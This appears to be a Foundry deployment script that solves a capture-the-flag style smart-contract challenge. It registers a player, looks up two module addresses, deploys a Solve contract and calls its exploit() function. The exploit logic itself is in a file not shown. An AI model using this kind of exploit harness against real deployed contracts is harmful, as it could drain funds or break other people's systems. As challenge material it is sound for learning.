// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import "../src/Solve.sol";

interface IAfterimageTransit {
    function returndataByLearner(address learner) external view returns (address);
    function transientByLearner(address learner) external view returns (address);
}

contract SolveScript is Script {
    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address challengeAddr = vm.envAddress("CHALLENGE_ADDRESS");
        address player = vm.addr(pk);

        vm.startBroadcast(pk);

        // Step 1: register
        (bool ok,) = challengeAddr.call(abi.encodeWithSignature("register()"));
        require(ok, "register failed");

        // Step 2: get module addresses
        address rdAddr = IAfterimageTransit(challengeAddr).returndataByLearner(player);
        address trAddr = IAfterimageTransit(challengeAddr).transientByLearner(player);

        // Step 3: deploy solver and exploit
        Solve solver = new Solve(challengeAddr, rdAddr, trAddr);
        solver.exploit();

        vm.stopBroadcast();
    }
}
